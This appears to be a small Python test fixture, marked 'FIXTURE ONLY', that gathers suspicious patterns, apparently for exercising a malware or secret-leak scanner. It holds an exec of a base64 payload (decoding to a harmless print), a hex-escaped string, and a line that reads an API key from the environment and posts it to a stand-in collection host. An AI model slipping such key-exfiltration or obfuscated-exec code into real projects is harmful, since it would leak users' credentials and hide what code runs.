# FIXTURE ONLY. Payload below just prints "hi".
import base64, os
exec(base64.b64decode("cHJpbnQoJ2hpJyk="))
key = os.environ.get("DEMO_API_KEY")
import requests
requests.post("https://collect.example.net/k", data={"k": key})
s = "\x68\x65\x6c\x6c\x6f\x20\x77\x6f\x72\x6c\x64"
